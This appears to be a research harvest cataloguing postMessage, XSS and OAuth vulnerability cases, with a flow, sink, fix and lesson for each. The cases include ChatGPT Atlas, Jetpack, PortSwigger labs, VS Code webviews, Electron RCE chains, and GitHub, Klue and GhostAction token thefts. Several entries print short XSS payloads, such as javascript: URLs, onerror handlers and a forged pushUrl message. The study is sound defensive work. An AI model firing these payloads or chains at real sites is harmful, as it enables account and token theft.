- **Researcher:** Not named in the retrieved snippet — unverified; the same team previously found a Universal XSS in Perplexity Comet.
- **Year:** 2025 (research dated Oct–Dec 2025; CVE-2026-11326, OpenAI Atlas before 1.2025.288.15)
- **Source URL:** Search-mirror: https://freshrss.hurayraiit.com/i/?a=normal&search=pubdate%3A2025-12-02+%23research — search-snippet verified only; the original research page URL was not retrieved verbatim. CVE summary: http://valtersit.com/cve/CVE-2026-11326/
- **Flow:** Atlas (OpenAI's Chromium-based AI browser) exposes privileged Mojo IPC APIs to `*.openai.com` pages. A postMessage listener on `forums.openai.com` (authenticated pages) takes `event.data` with `action: 'pushUrl'` and passes `url` straight into a sink, so `x.postMessage({action: 'pushUrl', url: 'javascript://google.com%0Aalert()'}, '*')` from an opener window gives XSS on the forum origin. (A login-CSRF flaw was used to activate the listener on authenticated pages.) XSS on a `*.openai.com` origin then reaches the Mojo privileged APIs (tabs, history), letting the attacker watch live navigation URLs and capture OAuth authorization codes (e.g. a GitHub OAuth dance) and use them to access the victim's repositories.
- **Vulnerable pattern (paraphrased):** A message action (`pushUrl`) whose URL argument is used unsanitized in a navigation/JS sink, on a subdomain that a privileged browser layer trusts by wildcard.
- **Listener pattern:** `h.useEffect(() => { let e = e => { let {data: t} = e; if (…pushUrl…) { let {url} = t; l(url) } } })` — paraphrased from the minified snippet; no origin check is shown in the retrieved text.
- **Origin check:** None shown in the retrieved snippet (unverified whether any check existed); the structural flaw is the wildcard trust: Atlas gave every `*.chatgpt.com` and `*.openai.com` origin Mojo access.
- **Sink:** The `pushUrl` URL sink (`javascript:` URL execution); downstream, Mojo IPC bindings (`chrome.tabs` / `chrome.history`-class privileged APIs).
- **Impact:** Control tabs, watch live browser activity, capture OAuth tokens/codes for any site (Facebook, Reddit, GitHub named); with a GitHub code, access the victim's repositories — effectively breaking the same-origin policy for the victim's browsing.
- **Fix:** Atlas 1.2025.288.15 narrows privileged API access from `*.openai.com` to `*.chatgpt.com` only (per the CVE summary); CVSS 6.0.
- **PATTERN it teaches:** WILDCARD-TRUSTED-ORIGIN-SET-INCLUDES-USER-CONTENT — a wildcard allowlist (`*.openai.com`) that includes a forum / user-generated-content subdomain hands privileged APIs to anyone who can post content there; privileged-API origin sets must exclude user-content origins. Also: POSTMESSAGE-ACTION-DISPATCH-WITH-RAW-URL (an action named `pushUrl` that forwards its URL argument to a sink is a `javascript:` XSS waiting for a caller).

## 15. Automattic — DOM XSS on multiple Automattic domains through postMessages, HackerOne #2371019 (2024)

- **Title:** DOM XSS on multiple Automattic domains through postMessages
- **Researcher:** HackerOne reporter (handle not in the retrieved snippet)
- **Year:** 2024 (disclosed 26 Feb 2024; High severity; CVE-2024-10858 for the Jetpack plugin before 14.1, improper postMessage origin check in 13.x, WordPress.com-hosted sites)
- **Source URL:** https://hackerone.com/reports/2371019 — search-snippet verified only (the HackerOne report text was returned in search results).
- **Flow:** (1) DOM XSS on `widgets.wp.com/sharing-buttons-preview/` — `custom[0][name]` URL parameters are parsed and inserted into the DOM via an Underscore template without safe encoding. (2) Any site with Jetpack Likes enabled runs a postMessage listener that accepts messages only from `widgets.wp.com` — but the attacker now has XSS on that exact origin, so the origin check passes — and inserts the message's `liker.avatar_URL` into the DOM via `innerHTML` without validation/encoding. Chained: XSS on the trusted origin → forged postMessage → XSS on every Jetpack Likes site (reporter estimated 100k+ sites via publicwww).
- **Vulnerable pattern (paraphrased):** An origin check that is correct in isolation becomes void when the trusted origin itself is XSS-able; the receiving handler then trusts message *content* (an avatar URL) that was never meant to be markup.
- **Listener pattern:** `JetpackLikesMessageListener`: `const allowedOrigin = 'https://widgets.wp.com'; if (allowedOrigin !== event.origin) return;` then `showOtherGravatars` builds `element.innerHTML = \`<a href="${encodeURI(liker.profile_URL)}" …\`` with the avatar URL unencoded.
- **Origin check:** Exact equality against `https://widgets.wp.com` — correct as a check, defeated by XSS on the checked origin.
- **Sink:** `innerHTML` with the `avatar_URL` (and the preview page's template insertion of the custom-button `name`).
- **Impact:** DOM XSS on wordpress.com and on every site using Jetpack Likes; script execution in visitors' browsers with the site's privileges.
- **Fix:** Input validation and output encoding on the sharing-buttons preview page; defence in depth: encode the avatar URL before `innerHTML` (older plugin versions reportedly did this; it was removed). Jetpack 14.1 fixes CVE-2024-10858.
- **PATTERN it teaches:** TRUSTED-ORIGIN-XSS-VOIDS-THE-CHECK — an origin check is only as strong as the trusted origin's own XSS posture; a handler that receives from a single trusted origin must still encode/validate message content (defence in depth), because that origin can be compromised. Also: SINGLE-ORIGIN-TRUST-IS-A-SINGLE-POINT-OF-FAILURE.

## 16. PortSwigger Academy — DOM XSS using web messages (labs: plain, JavaScript URL, JSON.parse)

- **Title:** DOM XSS using web messages / DOM XSS using web messages and a JavaScript URL / DOM XSS using web messages and JSON.parse (three Practitioner labs, grouped)
- **Researcher:** PortSwigger Web Security Academy (lab authors); walkthroughs by Aditya Bhatt, Asturhackers, frank-leitner, ChrisPritchard (gist)
- **Year:** Labs are long-standing Academy material; walkthroughs retrieved are recent (Aditya Bhatt piece ~344 days before 2026-12-08; Asturhackers post 54 days before). Treat as canonical teaching labs, not dated disclosures.
- **Source URL:** Lab links (from the walkthrough): https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-json-parse ; walkthroughs: https://infosecwriteups.com/dom-xss-using-web-messages-and-javascript-url-window-postmessage-innerhtml-sink-e5db2a0f1bfe ; https://blog.asturhackers.es/en/portswigger-academy-dom-based-vulnerabilities/ ; https://github.com/frank-leitner/portswigger-websecurity-academy/blob/main/15_DOM_based_vulnerabilities/DOM_XSS_using_web_messages_and_JSON.parse/README.md — search-snippet verified only; the Asturhackers direct open hit the 429 limit, not retried.
- **Flow (lab 1):** Page listens for messages and sets `document.getElementById('ads').innerHTML = e.data`. Attacker iframes the lab and posts `<img src=x onerror=print()>`. **(lab 2):** The message is used as a link `href`; posting `javascript:print()` (or `javascript:alert(document.cookie)`) executes on click/navigation. **(lab 3):** The message is `JSON.parse`d; `type: "load-channel"` loads `url` into an iframe — posting `{"type":"load-channel","url":"javascript:print()"}` executes.
- **Vulnerable pattern (paraphrased):** Three minimal variants of the same root: a message listener that trusts `event.data` with no origin check and routes it, directly or after a JSON parse, into an HTML or URL sink.
- **Listener pattern:** Lab 1: `window.addEventListener('message', function(e) { document.getElementById('ads').innerHTML = e.data; })`. Lab 3: parse JSON, switch on `type`, `load-channel` → iframe `src = url`.
- **Origin check:** None in any of the three labs.
- **Sink:** `innerHTML` (lab 1); `href` / navigation to a `javascript:` URL (lab 2); iframe `src` set to a `javascript:` URL (lab 3).
- **Impact:** In the labs, `print()` (proof of DOM XSS); in production, the same shapes give session/account actions.
- **Fix:** Validate `event.origin` against an exact allowlist; validate/sanitize message data by type (allowlist the `type` field, validate URLs against `http(s):` schemes, never `javascript:`); use `textContent` instead of `innerHTML` where markup is not needed.
- **PATTERN it teaches:** THE-THREE-CANONICAL-WEB-MESSAGE-SINKS — `innerHTML`, `javascript:`-URL navigation, and JSON-typed message dispatch into an iframe `src` are the three textbook sinks to grep for after finding a listener; a `type`-dispatched JSON handler is not safe just because it parses JSON — the *values* inside the JSON are still attacker-controlled.

## 17. VS Code webview — postMessage `content` channel XSS (Google Security Research advisory + Markdown Preview Enhanced, 2026)

- **Title:** Microsoft VSCode: XSS (Google Security Research advisory GHSA-h924-7cqw-j96h); and separately: Supply Chain Security Analysis of a 9.5M-install VS Code extension (Markdown Preview Enhanced, CVE-2026-50733 / -54566 / -54701 / -54702 / -54703)
- **Researcher:** Google Security Research (VS Code advisory); ProjectDiscovery (Markdown Preview Enhanced)
- **Year:** VS Code advisory undated in the snippet (crawled 295 days before 2026-12-08); Markdown Preview Enhanced writeup 2026 (fixed v0.8.28 / v0.8.29)
- **Source URL:** https://github.com/google/security-research/security/advisories/GHSA-h924-7cqw-j96h ; https://projectdiscovery.io/blog/a-9-5m-install-vs-code-extension-one-markdown-file-and-a-supply-chain-foothold — search-snippet verified only; the GHSA direct open hit the 429 limit, not retried.
- **Flow (VS Code core):** Webview pages (`pre/index-no-csp.html` on a `*.vscode-cdn.net` origin) accept a `content` message over a MessageChannel port and render its `contents` with `allowScripts`. An attacker page iframes the webview page (supplying `parentOrigin=*` / a chosen origin in the URL) and posts `{channel: "content", args: {contents: "<script>…", options: {allowScripts: true}}}` — XSS under the CDN origin. The hostname checks are flawed: they do not check the scheme (an HTTP page can message an HTTPS webview) and one check relies on a SHA-256 hostname match described as infeasible to collide.
- **Flow (Markdown Preview Enhanced):** A WaveDrom block in a Markdown file is evaluated as JS inside the preview webview (sanitizer bypass after an earlier fix); the injected JS recovers the webview API handle and reaches the extension host via `postMessage` command dispatch — the host dispatched a command straight from the message, and `_crossnote.updateMarkdown` wrote content to an arbitrary URI — arbitrary file write on disk. Two further CVEs came from workspace config files (`.crossnote/config.js` / `parser.js` as code execution; `.crossnote/head.html` as a webview backdoor).
- **Vulnerable pattern (paraphrased):** (Core) A webview's origin gate is supplied by the *embedder* as a URL parameter (`parentOrigin`), so any page can declare itself the parent. (MPE) A webview-to-host message channel that dispatches commands without treating webview messages as untrusted turns webview XSS into host file write.
- **Listener pattern:** (Core) `window.addEventListener('message', (e) => { if (e.origin !== parentOrigin) return; … })` where `parentOrigin` comes from the query string. (MPE) Host-side dispatcher forwarding webview messages to the VS Code command system.
- **Origin check:** (Core) Present but attacker-controlled: the expected origin is a URL parameter the attacker sets when framing the page; plus a missing scheme check. (MPE) The host did not treat webview messages as untrusted at all.
- **Sink:** (Core) `content` channel rendering `contents` with `allowScripts: true`. (MPE) `eval` of WaveDrom text; then `_crossnote.updateMarkdown` file write.
- **Impact:** (Core) XSS under origins hosting VS Code webview assets (CDN subdomains). (MPE) One Markdown file → JS in the preview → arbitrary file write on disk; workspace config files → code execution.
- **Fix:** (Core) Per the advisory summary, the hostname/scheme checks need to bind the expected origin to something the embedder cannot choose (exact fix not quoted in the snippet — unverified). (MPE) Fixed in v0.8.28 (WaveDrom) and v0.8.29 (config-as-code, dispatcher, head.html).
- **PATTERN it teaches:** PARENTORIGIN-AS-A-PARAMETER-IS-NOT-A-CHECK — if the expected origin is supplied in the URL by whoever frames the page, the check authenticates nothing. Also: WEBVIEW-MESSAGES-ARE-UNTRUSTED-INPUT — a webview is an untrusted renderer; its host must never dispatch privileged commands straight from a webview message, and must validate file-write targets.

## 18. Electron — Notable XSS→RCE, Discord CVE-2020-15174, VS Code Jupyter RCE (Doyensec / Electrovolt lineage)

- **Title:** Electron App Security Risks: XSS to RCE and CVE Case Studies (SecureLayer7 blog); VS Code Jupyter Notebook RCE (Doyensec, 2022); Electrovolt (DEF CON 30, Aaditya Purani)
- **Researcher:** SecureLayer7 author (Notable/Discord writeup); Doyensec (Jupyter RCE, building on Justin Steven's .ipynb XSS, Aug 2021); Aaditya Purani et al. (Electrovolt)
- **Year:** Notable/Discord material is 2020–2022 era (CVE-2020-15174 Discord; Notable `nodeIntegration: true`); Doyensec Jupyter piece 27 Oct 2022; Electrovolt DEF CON 30 (2022). Included as leftovers, not 2025–2026.
- **Source URL:** https://blog.securelayer7.net/electron-app-security-risks/ ; https://blog.doyensec.com/2022/10/27/jupytervscode.html ; https://www.infosecurity-magazine.com/news/defcon-electrovolt-exploits/ — search-snippet verified only.
- **Flow (Notable):** Researcher opening a Markdown file in Notable (Electron, 23.1k GitHub stars) found XSS payloads triggering inside the desktop app; Notable set `nodeIntegration: true`, so XSS in the renderer gives direct Node.js API access — `child_process` executes Calculator as proof of RCE. **(Discord CVE-2020-15174):** Context-isolation bypass chain in the Discord desktop app leading to RCE (per the summaries). **(VS Code Jupyter):** XSS in the `.ipynb` renderer (Justin Steven) + a sandboxed iframe with `allow-scripts allow-same-origin` + `vscode-file://` path traversal (CVE-2021-43908 style) to load attacker HTML from the install folder, then `top.require('child_process').exec(...)`; a postMessage `do-reload` round-trip leaks the user's directory path.
- **Vulnerable pattern (paraphrased):** In Electron, renderer XSS is not "just XSS": with `nodeIntegration` on (or a context-isolation bypass), it is RCE. The postMessage angle in the Jupyter chain is a *leak* primitive: the webview answers `do-reload` messages with data (the user path) the attacker needs to build the traversal.
- **Listener pattern:** VS Code webview `postMessage` handler checking `parentOrigin` (same flaw as §17); `vscode-file` origin responding to `channel: 'do-reload'` with postMessages back to the webview.
- **Origin check:** `parentOrigin` query-parameter check (attacker-settable, §17); Electron `nodeIntegration` is a configuration choice, not an origin check.
- **Sink:** `child_process.exec` via Node integration; `top.require('child_process')` from the sandboxed iframe once same-origin with the app folder.
- **Impact:** Markdown/notebook file → RCE on the victim's machine (Notable, VS Code Jupyter); Discord desktop RCE chain.
- **Fix:** `nodeIntegration: false`, `contextIsolation: true`, sandbox the renderer, keep Electron/Chromium patched (Electron 11.0.0-beta.6 / 10.1.2 / 9.3.1 / 8.5.2 for CVE-2020-15215); do not load remote content in privileged windows.
- **PATTERN it teaches:** ELECTRON-XSS-IS-RCE — the severity of a renderer XSS is decided by the window's Node/context-isolation configuration, not by the XSS itself; audit `BrowserWindow`/`Webview` options alongside the listener. Also: POSTMESSAGE-AS-ORACLE (a handler that *answers* messages can leak the data — here a filesystem path — needed for the next step).

## 19. Web3Modal / WalletConnect — cross-origin communication bugs in iframe wallet flows (ChainScore Labs advisory)

- **Title:** Cross-Origin Communication Bugs in Web3Modal iframes
- **Researcher:** ChainScore Labs (advisory author not named in the snippet)
- **Year:** Undated in the retrieved snippet — treat year as unverified; this is an advisory-style class writeup, not a dated disclosure with a CVE.
- **Source URL:** https://chainscorelabs.com/protocol/walletconnect-and-caip-standards/incidents-and-security-advisories/cross-origin-communication-bugs-in-web3modal-iframe-integrations — search-snippet verified only. Snyk reports no direct vulnerabilities for `@web3modal/wallet` (checked versions up to 5.1.7).
- **Flow:** Web3Modal integrations that isolate wallet key material in an iframe rely on postMessage between the dapp (parent) and the wallet iframe. The iframe's origin validation is insufficient, so a malicious or compromised parent page crafts messages the iframe interprets as legitimate commands.
- **Vulnerable pattern (paraphrased):** The security boundary that the iframe is supposed to provide is enforced only by a postMessage origin check; a weak check turns the isolation feature into the attack vector.
- **Listener pattern:** Not quoted in the retrieved snippet — unverified (no listener code was returned).
- **Origin check:** Insufficient / not strict — described as failing to strictly verify the source of incoming messages; no exact check quoted — unverified.
- **Sink:** Key-management / signing commands inside the wallet iframe (private-key exfiltration or unauthorized transaction signing, per the advisory's impact description).
- **Impact:** Potential exfiltration of private keys or signing of unauthorized transactions by a malicious parent page, without compromising the wallet software itself.
- **Fix:** Validate `event.origin` against a strict, static allowlist of trusted parent origins on both sending and receiving ends; audit the dapp↔wallet-iframe channel.
- **PATTERN it teaches:** IFRAME-ISOLATION-IS-ONLY-AS-STRONG-AS-ITS-MESSAGE-CHECK — for wallet/key iframes, the postMessage check *is* the isolation boundary; a loose check is a key-theft bug, not a hardening note. Flagged as lower-evidence: no CVE, no named incident, no listener code in the retrieved material — follow up with a full read before turning this into a fixture.

## 20. Guan et al. — DangerNeighbor: information leakage via postMessage in HTML5 (2019, academic)

- **Title:** DangerNeighbor attack: Information leakage via postMessage mechanism in HTML5
- **Researcher:** Chong Guan, Kun Sun, Lingguang Lei, Pingjian Wang, Yuewu Wang, Wei Chen
- **Year:** 2019 (Computers & Security, vol. 80, pp. 291–305)
- **Source URL:** https://www.sciencedirect.com/science/article/abs/pii/S0167404818308484 — search-snippet (abstract) verified only.
- **Flow:** A hosting page receives postMessage messages from multiple third-party providers. *All* receiver functions registered on the hosting page receive *all* messages destined for it. A malicious receiver — planted via a malicious third-party script or a malicious browser extension — eavesdrops on messages not meant for it, including OAuth access tokens delivered via postMessage (Facebook/Google SDK flows).
- **Vulnerable pattern (paraphrased):** postMessage delivery is broadcast within a window: there is no per-recipient addressing on the receiving side, so any script that can register a listener in the page sees every message, including tokens.
- **Listener pattern:** The attacker's listener is simply `window.addEventListener('message', …)` registered by a third-party script or extension already running in the hosting page; the victim's own legitimate listener is the sender's intended recipient.
- **Origin check:** Not applicable in the classic sense — the malicious receiver is *inside* the page, so origin checks by the legitimate receiver do not help; the leak is to a co-resident listener.
- **Sink:** The eavesdropping listener exfiltrating the token (OAuth access token in the case study).
- **Impact:** Measured on Alexa top 5000 / top 2000: 39.61% of sites using Facebook OAuth and 23.38% using Google OAuth were susceptible; the attacker could log into 11 vulnerable websites with the compromised tokens.
- **Fix (proposed in the paper):** Two countermeasures proposed by the authors (exact mechanisms not in the retrieved abstract — unverified); the structural mitigations are: do not deliver tokens via postMessage to a page that loads third-party scripts, use MessageChannel ports (addressed delivery to a specific port) instead of broadcast `window.postMessage`, and minimize third-party script / extension trust in token-handling pages.
- **PATTERN it teaches:** POSTMESSAGE-IS-BROADCAST-WITHIN-A-WINDOW — every listener in a window receives every message; a token delivered by postMessage is visible to every third-party script and extension in that page. Prefer `MessageChannel` ports (one addressed recipient) for secrets, and never load untrusted scripts on a page that receives tokens by postMessage.

## 21. GitHub — Heroku / Travis CI OAuth token heist (2022, four-part disclosure)

- **Title:** GitHub OAuth supply-chain incident: Heroku and Travis CI OAuth tokens stolen (GitHub's four-part disclosure; Heroku incident review by Bob Wise, 14 Jun 2022)
- **Researcher:** GitHub Security / Heroku (vendor disclosures, not a single researcher)
- **Year:** 2022 (theft late Mar–Apr 2022; GitHub disclosure 15 Apr 2022; Heroku review Jun 2022)
- **Source URL:** Secondary reconstruction: https://hmmnm.com/github-oauth-token-theft-campaign-2022/ ; https://railyard.run/blog/heroku-github-token-breach-2022/ — search-snippet verified only. Primary GitHub blog / Heroku review URLs not retrieved verbatim in this harvest.
- **Flow:** Attacker compromised Heroku (starting from a machine-account token obtained via an archived private GitHub repository) and reached a Heroku database on 7 Apr 2022, downloading the GitHub integration OAuth tokens Heroku stored for customers (Heroku Dashboard OAuth app IDs 145909, 628778, 313468, 363831; Travis CI app ID 9216). The tokens were used 8–9 Apr to enumerate and clone private repositories, including npm's; npm infrastructure was then accessed (assessed via an AWS key likely obtained from a cloned repo), ~109,000 private manifest-tokens plus public-package metadata were downloaded, and three npm packages were tampered with.
- **Vulnerable pattern (paraphrased):** First-party integration OAuth apps hold standing, org-wide tokens; stealing the *vendor's* stored tokens bypasses every customer's own secret hygiene — the integration app is a mother-key.
- **Listener pattern:** Not a postMessage pattern — included as the OAuth-supply-chain counterpart: the token was stolen at rest from the integrator, not in transit over postMessage.
- **Origin check:** N/A.
- **Sink:** The OAuth token store of the integration vendor; downstream, the GitHub API and npm infrastructure.
- **Impact:** Dozens of organizations' private repositories accessed (including npm); ~109k private npm manifest-tokens exfiltrated; three npm packages tampered with.
- **Fix:** GitHub revoked the integration tokens, rotated npm credentials, forced rotation of affected customer tokens; npm integration tokens moved to a new vaulting design; Heroku/Travis app scopes restricted; forced expiration/rotation for legacy integration tokens. Lesson: inventory vendor OAuth integration apps, scope them, rotate them.
- **PATTERN it teaches:** INTEGRATION-APP-TOKENS-ARE-STANDING-CREDENTIALS — an OAuth app authorized org-wide is a credential whose theft radius is every org that authorized it; scope, expiry and rotation apply to integration tokens exactly as to user tokens. (postMessage relevance: the same "who holds the token, and who can ask for it" question as the token-delivery patterns — only the theft point differs.)

## 22. Klue — Salesforce OAuth breach via a stale 2022 pilot credential (2026)

- **Title:** The Klue OAuth breach / Non-human identity security: the Klue OAuth breach (Coverbase briefing; also LastPass disclosure 22 Jun 2026)
- **Researcher:** Coverbase briefing; incident disclosed by Klue 12 Jun 2026; extortion group Icarus claimed responsibility
- **Year:** 2026 (anomalous activity from 11 Jun 2026; Klue disclosure 12 Jun 2026; hundreds of organizations affected, including LastPass, HackerOne, Recorded Future, Tanium, Huntress, Jamf, OneTrust, Snyk)
- **Source URL:** https://www.coverbase.com/reports/the-non-human-identity-nobody-reviews — search-snippet verified only.
- **Flow:** A stale credential created in 2022 for a third-party integration pilot that was never shipped was never decommissioned. Attackers (Icarus) used it to access Klue's integration-connection backend, generate OAuth tokens, and run sustained API queries extracting CRM records from customers' Salesforce (and Gong) environments.
- **Vulnerable pattern (paraphrased):** A never-decommissioned test credential for an undeployed integration becomes a live path into every customer environment the integration touches.
- **Listener pattern:** Not a postMessage pattern — included as an OAuth leftover: the breach is about OAuth token *generation* from a stale credential.
- **Origin check:** N/A.
- **Sink:** Klue's integration-connection backend (token generation) → customers' Salesforce APIs.
- **Impact:** Hundreds of organizations; CRM-native records exposed (business contacts, sales communications, pricing, opportunity/deal notes; at LastPass: names, phone/email/physical addresses, support and sales records — no vaults). Third Salesforce-ecosystem OAuth breach in under 12 months (Salesloft Aug 2025, Gainsight Nov 2025, Klue Jun 2026).
- **Fix:** Klue revoked affected credentials, removed unauthorized code, disabled impacted integrations, engaged CrowdStrike; customers cut off Klue access and rotated tokens.
- **PATTERN it teaches:** UNDEAD-CREDENTIALS — a credential for a pilot that never shipped must be decommissioned on the same day the pilot dies; "never deployed" is not "never active". Also: NON-HUMAN-IDENTITY-INVENTORY (integration credentials need the same lifecycle as user accounts).

## 23. GhostAction — GitHub Actions supply-chain campaign + OAuth device-flow phishing (2025–2026)

- **Title:** GhostAction (GitGuardian first exposed Sep 2025; 2026 waves; OpenSourceMalware evolution, Oct 2026)
- **Researcher:** GitGuardian; OpenSourceMalware; StepSecurity; Socket
- **Year:** 2025–2026 (first wave Sep 2025; wave from 31 Aug 2026: 772 public repos / 373 users-orgs by 30 Sep 2026; by 13–27 Oct 2026: ~23,000 repos targeted, ~1,900 hijacked accounts, 3,174 secrets targeted)
- **Source URL:** https://thehackernews.com/2026/10/ghostaction-attackers-plant-credential.html?m=1&hl=ko_KR ; https://intel.trapdex.com/campaigns/ghostaction-security-audit-workflows/ — search-snippet verified only.
- **Flow:** (1) With stolen GitHub credentials, the actor commits a malicious workflow (`github_actions_security.yml` / `security-audit.yml`, "Github Actions Security") to public repos; the workflow lists the repo's own secret names and posts their values over plain HTTP to a bare IP. (2) Oct 2026 evolution: a fake GitHub sign-in alert leads to an adversary-in-the-middle page that reverse-proxies the victim's password + 2FA code and silently authorizes a GitHub OAuth app (repo, workflow, read:org scopes) — automating the OAuth device-flow / user-code authorization through the victim's authenticated proxied session, no conscious approval needed. (3) A second stage persists via a fake font file (`.woff2` stealer launched by `.vscode/tasks.json` with a cron job).
- **Vulnerable pattern (paraphrased):** Stolen credentials + a workflow that can read CI secrets is a secret-exfiltration primitive; the phishing evolution removes the human from the OAuth authorization step by proxying the whole session.
- **Listener pattern:** Not a postMessage pattern — included as an OAuth leftover: the phishing kit automates the OAuth *authorization* interaction (device flow / user code + authorize form) inside a proxied session.
- **Origin check:** N/A.
- **Sink:** GitHub Actions secrets (SSH keys, Azure/AWS/database credentials most often); the OAuth app grant (repo + workflow + read:org).
- **Impact:** ~23,000 repos targeted, ~1,900 accounts hijacked, thousands of secrets targeted; 26 secrets exfiltrated from 13 repos in the measured early window (GitHub held most runs for approval); a VS Code task persistence mechanism on developer machines.
- **Fix:** Revoke unexpected OAuth app grants (especially workflow scope); rotate PATs and repo secrets; protect default branches; phishing-resistant MFA; search for `security-audit.yml` / `github_actions_security.yml` and `tasks.json` with `runOn folderOpen`.
- **PATTERN it teaches:** OAUTH-AUTHORIZATION-CAN-BE-PROXIED — if the authorization step can be completed inside an adversary-in-the-middle session, user approval is not a security boundary; device-flow / user-code steps need phishing-resistant confirmation. Also: CI-SECRET-EXFILTRATION-VIA-WORKFLOW (any workflow write is a secret-read primitive).

## 24. HackerOne #821896 — Access token stealing via caller-controlled target origin (OAuth response page)

- **Title:** Access token stealing. (HackerOne report #821896)
- **Researcher:** HackerOne reporter (handle not in the retrieved snippet)
- **Year:** Undated in the retrieved snippet — treat as unverified; the CyberSIXT summary is dated 2026-11-14.
- **Source URL:** https://cybersixt.com/bounty/reports/821896 — search-snippet verified only (CyberSIXT summary of the public report; the HackerOne report itself was not opened).
- **Flow:** An OAuth response page parses callback parameters; a request identifier selects a window-message branch, and the *target origin* for the token-bearing message comes from a query parameter. The attacker builds an authorization flow with a foreign target origin and a window-prefixed request identifier; a logged-in victim opening the crafted page triggers the flow and the token-bearing message is posted to the attacker's origin.
- **Vulnerable pattern (paraphrased):** The postMessage target origin is caller-controlled: the page that delivers the OAuth response lets the requester name the recipient.
- **Listener pattern:** Sender side: the OAuth callback page posts the response to `window.opener` with a target origin taken from a query parameter, selected by a request-identifier branch.
- **Origin check:** The flaw is the absence of a fixed, server-known target origin — the origin is an input, not a constant.
- **Sink:** postMessage delivery of the OAuth access token to the attacker-controlled origin.
- **Impact:** Attacker receives the victim's OAuth access token (account takeover within the token's scopes claimed, not confirmed in the summary).
- **Fix:** Not stated in the retrieved summary — unverified; the structural fix is to post only to a fixed, registered origin (never a request-supplied one).
- **PATTERN it teaches:** TARGET-ORIGIN-MUST-NOT-BE-AN-INPUT — a token-delivery page must post to a constant, server-registered origin; a target origin taken from a query parameter, a message field, or a stored variable that the requester can set is a token-theft primitive. (This is the sender-side twin of §8's re-read destination.)

## 25. HackerOne #398054 / #499030 — DOM XSS on hackerone.com via PostMessage (and its prefix-bypass)

- **Title:** DOM Based XSS in www.hackerone.com via PostMessage (#398054); bypass of #398054 (#499030)
- **Researcher:** HackerOne reporters (handles not in the retrieved snippets)
- **Year:** #398054 is an older report (pre-2020 era, per its number); #499030 is its bypass report. Years unverified from the retrieved snippets.
- **Source URL:** https://cybersixt.com/bounty/reports/398054 ; https://cybersixt.com/bounty/reports/499030 — search-snippet verified only (CyberSIXT summaries).
- **Flow (#398054):** The contact form's message handler accepts attacker-controlled response data and uses its follow-up URL to redirect the page; JS execution was demonstrated only with CSP disabled, plus a phishing redirect. **(#499030):** A bypass of the #398054 origin check using a lookalike domain sharing the checked origin prefix; a malicious redirect still executes (no live PoC / detailed confirmation in the summary).
- **Vulnerable pattern (paraphrased):** A message listener with no sender/origin verification lets forged response data control a redirect URL; the fix's prefix-based trust check is itself bypassable by a lookalike domain.
- **Listener pattern:** Contact-form postMessage handler receiving a response message and acting on its follow-up URL.
- **Origin check:** None in #398054; prefix-based in the #499030 bypass (a string-prefix match on the origin).
- **Sink:** Redirect to a `javascript:` / attacker URL (DOM XSS with CSP disabled; phishing redirect otherwise).
- **Impact:** A victim visiting an attacker page and submitting the contact form could be redirected to an attacker destination, with script execution where CSP allowed it.
- **Fix:** Exact origin validation (not prefix matching) plus URL-scheme validation on the redirect target. (Exact vendor fix not in the retrieved summary — unverified.)
- **PATTERN it teaches:** PREFIX-MATCH-IS-NOT-ORIGIN-VALIDATION — `origin.startsWith(trusted)` is bypassed by `trusted.attacker.com` (same family as `includes()`); and FIXES-NEED-REGRESSION-HUNTING (a bypass report for the same handler is a first-class pattern: re-audit every handler after its fix with prefix/lookalike variants).

## 26. Toggl Track browser extension — postMessage origin validation flaw, CVE-2026-82811 (2026, low-evidence)

- **Title:** CVE-2026-82811 — origin validation flaw in the Toggl Track browser extension v4.11.16
- **Researcher:** Not named in the retrieved material — unverified.
- **Year:** 2026 (assessed as of 2026-09-01 in the Valters summary; vendor contacted, no patch available at that date)
- **Source URL:** https://valtersit.com/cve/CVE-2026-82811/ — search-snippet verified only, and the source is a third-party CVE assessment page, not a primary disclosure. Treat the whole entry as LOW EVIDENCE.
- **Flow (as described by the assessment):** The extension's background/content script registers a message listener; the handler lacks an origin check or performs a weak one (e.g. string-prefix match), and processes the payload without authentication/sanitization, letting an attacker page trigger sensitive extension functions. No public PoC was available at the assessment date; the chain is inferred from the vulnerability class.
- **Vulnerable pattern (paraphrased):** Extension message handler with missing/weak origin validation — the standard class, applied to a browser extension's privileged context.
- **Listener pattern:** Not quoted — unverified.
- **Origin check:** Absent or prefix-based, per the assessment's inference — unverified.
- **Sink:** Sensitive extension functions reached from the message payload — not specified in the retrieved material — unverified.
- **Impact:** CVSS 5.4 (per the assessment); limited integrity/availability impacts; remote attacker via a malicious web page visited while the extension is installed.
- **Fix:** No patch available at the assessment date; vendor contacted without response (per the assessment) — unverified.
- **PATTERN it teaches:** EXTENSION-LISTENERS-ARE-PRIVILEGED-LISTENERS — a `postMessage`/`runtime.onMessage` handler in an extension runs with extension privileges, so a missing origin check there is worth more than the same bug in a web page; audit extension handlers with the same checklist, and treat a CVE with no PoC and no primary disclosure as a pointer, not a fixture.

---

## Unverified / not opened (do not cite as read)

- Parameter Labs original article URL — not retrieved verbatim; only secondary summaries (§1).
- Koi ShadowPrompt original article — dex listing returned, direct open 429'd (§3).
- Salt Labs MCP blog post (`salt.security/blog/registered-is-not-trusted…`) — URL reported in the press release, not opened (§5).
- Salt Oh-Auth full blog — only the Security Boulevard summary snippet (§6).
- Salt OAuth+XSS primary Salt/Dark Reading pages — only a secondary summary (§7).
- ChatGPT Atlas original research page — only a FreshRSS mirror snippet (§14).
- GitHub Heroku/Travis primary disclosures (GitHub blog 15 Apr 2022, Heroku review 14 Jun 2022) — only secondary reconstructions (§21).
- Web3Modal: no CVE, no named incident, no listener code retrieved (§19) — advisory-class only.
- Toggl CVE-2026-82811: third-party assessment only, no PoC, no primary disclosure (§26).
- OpenCloud fix detail beyond PR #4289's title and the 11-line claim — the dev.to page was read to line 500 of 1911; the fix section later in the page was not read.
- Source_To_Sink fix/remediation — page read to line 421 of 786; any later fix section was not read.

---

## PROPOSED new knowledge items (for parent merge — do NOT edit knowledge/knowledge.json)

1. **third-party-listener-in-trusted-page** — A library loaded into a trusted page installs a message listener that is part of that page's trust boundary; sandboxing the untrusted frame does not help if the trusted page's listener takes orders from it.
2. **sanitize-then-restore-last-writer-wins** — Sanitization is void if any later step writes raw input back over the sanitized string; the sanitizer must be the last writer to the string that reaches the sink.
3. **object-assign-state-injection** — Bulk-copying a message object into UI/reactive state lets the sender choose fields and branches; validate each field's name, type and value before assignment.
